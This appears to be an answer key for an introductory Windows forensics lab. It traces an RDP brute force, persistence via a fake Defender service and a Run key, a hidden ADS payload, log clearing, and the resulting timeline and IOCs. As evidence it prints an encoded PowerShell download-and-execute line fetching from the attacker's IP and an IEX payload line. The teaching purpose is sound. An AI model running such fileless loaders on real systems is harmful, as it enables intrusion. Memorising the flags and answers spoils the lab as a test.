# Answers: Windows Basics

Course: SEC-100 (Cybersecurity Essentials) · Module 06 · Level 100 (OSCC-SEC)

Worked solutions to the lab in `../lab/`. Try each exercise yourself first. All commands assume you
are in the `lab/` directory and have run `python3 generate_artifacts.py`. Commands are shown for the
provided offline artifacts; the live-Windows equivalents are in the lab README's optional-path table.

---

## Exercise 1 — Orient yourself on the host

```bash
cat samples/system_info.txt
```

Reading the output:

- **OS Name:** Microsoft Windows 11 Pro
- **OS Version / Build:** 10.0.22631 (Build **22631**)
- **Domain:** `corp.local` — so the machine is **domain-joined**, not standalone.
- **Logon Server:** `\\DC01` — the Domain Controller it authenticates against.

Reasoning: the presence of a real `Domain:` value (not a workgroup) plus a `Logon Server` pointing at
a DC is what tells you this host is part of an Active Directory domain. A standalone machine would show
a workgroup and authenticate locally against its own SAM.

---

## Exercise 2 — Find the brute force

Count failed logons for jdoe:

```bash
python3 parse_events.py count --id 4625 --account jdoe
# -> 8
python3 parse_events.py list --id 4625
```

Or without the helper:

```bash
grep -c ',4625,' samples/security_events.csv          # 8
grep ',4625,' samples/security_events.csv | cut -d, -f9 | sort -u   # 10.10.14.22
```

- **Count:** **8** Event ID 4625 (failed logon) events, all for `jdoe`.
- **Source IP:** all 8 come from **10.10.14.22**.
- **Logon type:** **10**, which is **RemoteInteractive** — i.e. **RDP** (Remote Desktop). Eight
  failures in about 48 seconds (02:14:02 → 02:14:50) from one IP is a brute-force / password-guessing
  burst.

Detail on any one failure:

```bash
python3 parse_events.py show 4102
```

The `Status=0xC000006D` / `SubStatus=0xC000006A` pair means "bad password," confirming guessing rather
than, say, a disabled account.

---

## Exercise 3 — Find the successful break-in

List the successful logons and pick the one matching the attacker IP:

```bash
python3 parse_events.py list --id 4624
python3 parse_events.py show 4110
```

Output of record 4110:

```
Time     : 2026-11-03T02:15:03.000Z
EventId  : 4624
    TargetUserName   jdoe
    LogonType        10
    IpAddress        10.10.14.22
    TargetLogonId    0x3a5f21
```

- The attack's successful logon is **RecordId 4110** at **02:15:03** — Logon Type **10 (RDP)** from
  **10.10.14.22**, the *same IP* as the 8 failures, about 13 seconds after the last failure. The
  brute force worked.
- **Logon ID: `0x3a5f21`.** (The Logon ID ties later actions in a session back to this logon.)
- The earlier 4624 (**RecordId 4101**, 02:10:11) is **benign**: it is Logon Type **2 (interactive /
  at the console)** with no network IP (`-`) and a different Logon ID. That is jdoe's normal morning
  login at the keyboard, unrelated to the remote attacker.

---

## Exercise 4 — Decode what the attacker ran

Find the process-creation event and read the command line:

```bash
python3 parse_events.py list --id 4688
python3 parse_events.py show 4111
```

The `CommandLine` field is:

```
powershell.exe -nop -w hidden -enc SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5n
KCdodHRwOi8vMTAuMTAuMTQuMjIvdScpOyAjIFNFQzEwMC1XSU57ZW5jMGRlZF9wMHdlcnNoZWxsfQ==
```

`-nop -w hidden -enc` means "no profile, hidden window, run this Base64-encoded command" — a very
common malware launch pattern. Decode it:

```bash
python3 parse_events.py decode "SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vMTAuMTAuMTQuMjIvdScpOyAjIFNFQzEwMC1XSU57ZW5jMGRlZF9wMHdlcnNoZWxsfQ=="
```

Decoded:

```
IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.22/u'); # SEC100-WIN{enc0ded_p0wershell}
```

- It downloads a script from **`http://10.10.14.22/u`** (the attacker's host — same IP again) and runs
  it in memory with `IEX` (Invoke-Expression) — a fileless download-and-execute.
- **Marker: `SEC100-WIN{enc0ded_p0wershell}`**

> Note: real PowerShell `-EncodedCommand` is UTF-16LE Base64. The helper tries UTF-16LE first and
> falls back to UTF-8 (this sample is UTF-8), so you get clean text either way. On a live box you would
> run `[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b))`.

---

## Exercise 5 — Find the persistence service

Service-install event in the Security log:

```bash
python3 parse_events.py show 4112
```

```
EventId  : 7045
    ServiceName   WinDefendUpd
    ImagePath     C:\Windows\Temp\svc_update.exe
    StartType     auto start
    AccountName   LocalSystem
```

Confirm against the registry export:

```bash
grep -A5 WinDefendUpd samples/registry_export.reg
```

```
[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\WinDefendUpd]
"ImagePath"="C:\\Windows\\Temp\\svc_update.exe"
"ObjectName"="LocalSystem"
"DisplayName"="Windows Defender Update Helper"
```

- **Service name:** `WinDefendUpd` (display name "Windows Defender Update Helper").
- **ImagePath:** `C:\Windows\Temp\svc_update.exe`, auto-start, running as **LocalSystem** (SYSTEM —
  the most privileged account).
- **Why suspicious:** a genuine Defender component would live under `C:\Program Files\Windows
  Defender` or `C:\ProgramData\Microsoft\Windows Defender`, never in **`C:\Windows\Temp`**. A
  SYSTEM-level, auto-start service pointing at a world-writable temp directory is textbook malware
  persistence (MITRE ATT&CK T1543.003). Compare it with the legitimate `Spooler` entry right below,
  whose `ImagePath` is the expected `C:\Windows\System32\spoolsv.exe`.

---

## Exercise 6 — Find the autorun persistence and its marker

```bash
grep -A4 'CurrentVersion\\Run' samples/registry_export.reg
```

Under **HKEY_CURRENT_USER**'s Run key:

```
[HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run]
"Updater"="C:\\Users\\jdoe\\AppData\\Roaming\\upd.exe"
"MarkerNote"="SEC100-WIN{autorun_runkey_persist}"
```

- The suspicious autorun is the value **`Updater`**, launching
  **`C:\Users\jdoe\AppData\Roaming\upd.exe`** every time jdoe logs in (MITRE ATT&CK T1547.001).
  Legitimate `Run` entries (e.g. OneDrive) point into `Program Files` or vendor paths, not a bare
  executable in `AppData\Roaming`.
- **Marker: `SEC100-WIN{autorun_runkey_persist}`**

Quick find for just the marker:

```bash
grep -o 'SEC100-WIN{[^}]*}' samples/registry_export.reg
```

---

## Exercise 7 — Reveal the hidden Alternate Data Stream

```bash
cat samples/dir_listing.txt
```

The listing (from `dir /r`) shows extra stream lines beneath their files:

```
           182,344 invoice.pdf
               118 invoice.pdf:payload.ps1:$DATA
             1,045 notes.txt
                61 notes.txt:Zone.Identifier:$DATA
```

- The file carrying a hidden payload is **`invoice.pdf`**, with an ADS named **`payload.ps1`**
  (`invoice.pdf:payload.ps1`). Its 118 bytes are *not* counted in the 182,344-byte visible size — the
  whole point of ADS hiding (MITRE ATT&CK T1564.004).
- The captured stream contents at the bottom of the file read:

  ```
  IEX (gc $env:APPDATA\upd.ps1 -Raw)  # SEC100-WIN{hidden_in_ads_9c4e}
  ```

  **Marker: `SEC100-WIN{hidden_in_ads_9c4e}`**

- **Bonus — `notes.txt:Zone.Identifier`:** this is the **"Mark of the Web."** Windows automatically
  writes a `Zone.Identifier` ADS to files downloaded from the internet. Its `ZoneId=3` means "Internet
  zone," and the `ReferrerUrl=http://10.10.14.22/` shows the file was pulled from the attacker's host —
  more evidence pointing at the same IP.

On a live box you would reveal and read the stream with:

```powershell
Get-Item .\invoice.pdf -Stream *
Get-Content .\invoice.pdf -Stream payload.ps1
```

---

## Exercise 8 — Capstone: build the intrusion timeline

Pull the whole log in order:

```bash
python3 parse_events.py list
```

### Timeline (all times 2026-11-03, from the Security log)

| Time (UTC) | Event ID | What happened |
|---|---|---|
| 02:10:11 | 4624 (Type 2) | jdoe's normal **console** login — benign baseline |
| 02:14:02 → 02:14:50 | 4625 ×8 | **Brute force**: 8 failed RDP logons for jdoe from 10.10.14.22 |
| 02:15:03 | 4624 (Type 10) | **Successful RDP logon** for jdoe from 10.10.14.22 (Logon ID 0x3a5f21) |
| 02:16:10 | 4688 | **Encoded PowerShell** downloader runs (`http://10.10.14.22/u`) |
| 02:17:45 | 7045 | **Malicious service** `WinDefendUpd` installed (`C:\Windows\Temp\svc_update.exe`) |
| 02:18:30 | 4720 | **Backdoor account** `support_adm` created |
| 02:18:34 | 4732 | `support_adm` **added to local Administrators** |
| 02:21:00 | 1102 | **Audit log cleared** by `support_adm` — covering tracks |
| 06:02:11 | 4624 (Type 4) | Later benign `svc_backup` batch logon |

### IOC list

| IOC type | Value |
|---|---|
| Attacker IP | `10.10.14.22` |
| Compromised account | `CORP\jdoe` (domain user) |
| Backdoor account created | `WKSTN-07\support_adm` (local, added to Administrators) |
| Malicious service | `WinDefendUpd` → `C:\Windows\Temp\svc_update.exe` (LocalSystem, auto-start) |
| Autorun persistence | HKCU `Run` value `Updater` → `C:\Users\jdoe\AppData\Roaming\upd.exe` |
| ADS payload | `invoice.pdf:payload.ps1` (and `Zone.Identifier` referrer `http://10.10.14.22/`) |

### The two analysis questions

- **Covering tracks:** Event ID **1102** ("The audit log was cleared"), at 02:21:00, performed by the
  attacker's new `support_adm` account. Clearing logs is a standard anti-forensics move (MITRE ATT&CK
  T1070.001).
- **The event after the clear:** the 06:02:11 logon exists *after* 1102, which means logging resumed
  and this export was taken from the live host (or a forwarded copy) rather than being wiped entirely.
  The practical lesson: because an attacker who reaches high privilege can clear the local log, mature
  shops **forward events off the host to a SIEM** in real time, so clearing the local copy no longer
  destroys the evidence. The fact that you still have the pre-02:21:00 events at all tells you they
  were captured before (or shipped off the box before) the clear.

---

## Self-check quiz

Answers below the line.

1. What is the difference between **user mode** and **kernel mode**, and in which does a device driver
   run?
2. What is a Windows **service**, and why is "install a new service" a favourite persistence
   technique for attackers?
3. Which registry location launches programs automatically at user login, and give its two common
   hives (machine-wide and per-user)?
4. What is an **NTFS Alternate Data Stream**, and which `dir` switch reveals one?
5. A user is `WKSTN-07\jdoe` on one line and `CORP\jdoe` on another. What is the difference between
   these two accounts?
6. What is a **SID**, and why do permissions reference it rather than the account name?
7. Match the Event IDs to their meaning: 4624, 4625, 4688, 7045, 1102.
8. On a 4624/4625 event, what does **Logon Type 10** indicate, and why is a successful Type 10 from an
   external IP after a burst of 4625s alarming?
9. What does **UAC** do even when you are logged in as an administrator, and what is the hygiene
   recommendation that follows from it?
10. Name three Windows security-hygiene practices that would have slowed or detected the attack in
    this lab.

### Quiz answers

1. **User mode** runs ordinary applications with restricted privileges, each in its own isolated
   address space; **kernel mode** runs the OS core and has full access to memory and hardware. A
   **device driver runs in kernel mode**, which is why a malicious/vulnerable driver is so dangerous.
2. A **service** is a background process (no interactive user), started and managed by the Service
   Control Manager, usually at boot and often as a high-privilege account like LocalSystem. It is
   favoured for persistence because it **survives reboots and runs with high privilege automatically**
   (seen here as `WinDefendUpd`).
3. The **`...\CurrentVersion\Run`** key. Machine-wide:
   `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`; per-user:
   `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`.
4. An **ADS** is an extra, named stream of data attached to a file (`file:stream`) that does not
   appear in a normal listing and is not counted in the visible file size — a hiding place. **`dir /r`**
   reveals streams (as does `Get-Item -Stream *`).
5. `WKSTN-07\jdoe` is a **local account** stored only in WKSTN-07's SAM; `CORP\jdoe` is a **domain
   account** stored centrally in Active Directory and usable on any domain-joined machine. They are
   different principals with different SIDs.
6. A **SID (Security Identifier)** is the immutable internal identity of a principal (e.g.
   `S-1-5-...`). Permissions reference the SID because **names can be renamed while the SID stays
   constant**, so access decisions remain stable.
7. 4624 = successful logon; 4625 = failed logon; 4688 = new process created; 7045 = new service
   installed; 1102 = audit (event) log cleared.
8. **Logon Type 10 = RemoteInteractive (RDP).** A successful Type 10 from an external IP right after
   many 4625 failures from that *same* IP is the signature of a **successful RDP brute force / remote
   intrusion**.
9. Even for an administrator, **UAC gives processes a filtered standard-user token by default**;
   administrative actions require explicit **elevation** (the UAC prompt) to get the full admin token.
   Hygiene: **run as a standard user and elevate only per task**, and keep UAC enabled.
10. Any three of: enforce **least privilege** (no daily admin) and watch 4732; **account lockout /
    MFA and restricting RDP** to blunt the brute force (Ex 2–3); **patching**; **process-creation
    auditing (4688) with command lines / Sysmon**; **forwarding logs to a SIEM** so clearing the local
    log (1102) does not destroy evidence; **baselining Run keys and services** to alert on new or
    `Temp`-based entries; **application control / EDR** to stop drop-and-run from `C:\Windows\Temp`.
